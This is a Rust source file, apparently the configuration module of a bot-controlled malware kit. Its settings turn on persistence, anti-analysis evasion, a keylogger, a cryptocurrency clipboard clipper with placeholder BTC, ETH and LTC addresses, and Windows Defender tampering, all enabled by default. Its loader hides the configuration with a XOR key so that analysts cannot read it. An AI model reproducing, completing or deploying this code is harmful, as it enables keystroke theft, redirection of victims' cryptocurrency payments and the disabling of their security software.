use serde::{Deserialize, Serialize};

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct Config {
    pub bot_token: String,
    pub owner_id: Option<u64>,
    pub persistence_enabled: bool,
    pub anti_analysis_enabled: bool,
    pub keylogger_enabled: bool,
    pub clipper_enabled: bool,
    pub clipper_btc_address: String,
    pub clipper_eth_address: String,
    pub clipper_ltc_address: String,
    pub defender_tampering_enabled: bool,
}

impl Default for Config {
    fn default() -> Self {
        Self {
            bot_token: "YOUR_BOT_TOKEN".to_string(),
            owner_id: None,
            persistence_enabled: true,
            anti_analysis_enabled: true,
            keylogger_enabled: true,
            clipper_enabled: true,
            clipper_btc_address: "YOUR_BTC_ADDRESS".to_string(),
            clipper_eth_address: "YOUR_ETH_ADDRESS".to_string(),
            clipper_ltc_address: "YOUR_LTC_ADDRESS".to_string(),
            defender_tampering_enabled: true,
        }
    }
}

impl Config {
    pub fn load() -> Self {
        let obfuscated_config = include_bytes!(concat!(env!("OUT_DIR"), "/config.xor"));

        let xor_key = 0x5A;
        let config_json: String = obfuscated_config
            .iter()
            .map(|b| (b ^ xor_key) as char)
            .collect();

        if let Ok(config) = serde_json::from_str::<Config>(&config_json) {
            return config;
        }

        tracing::error!("Failed to parse obfuscated config. Using defaults.");
        Self::default()
    }
}
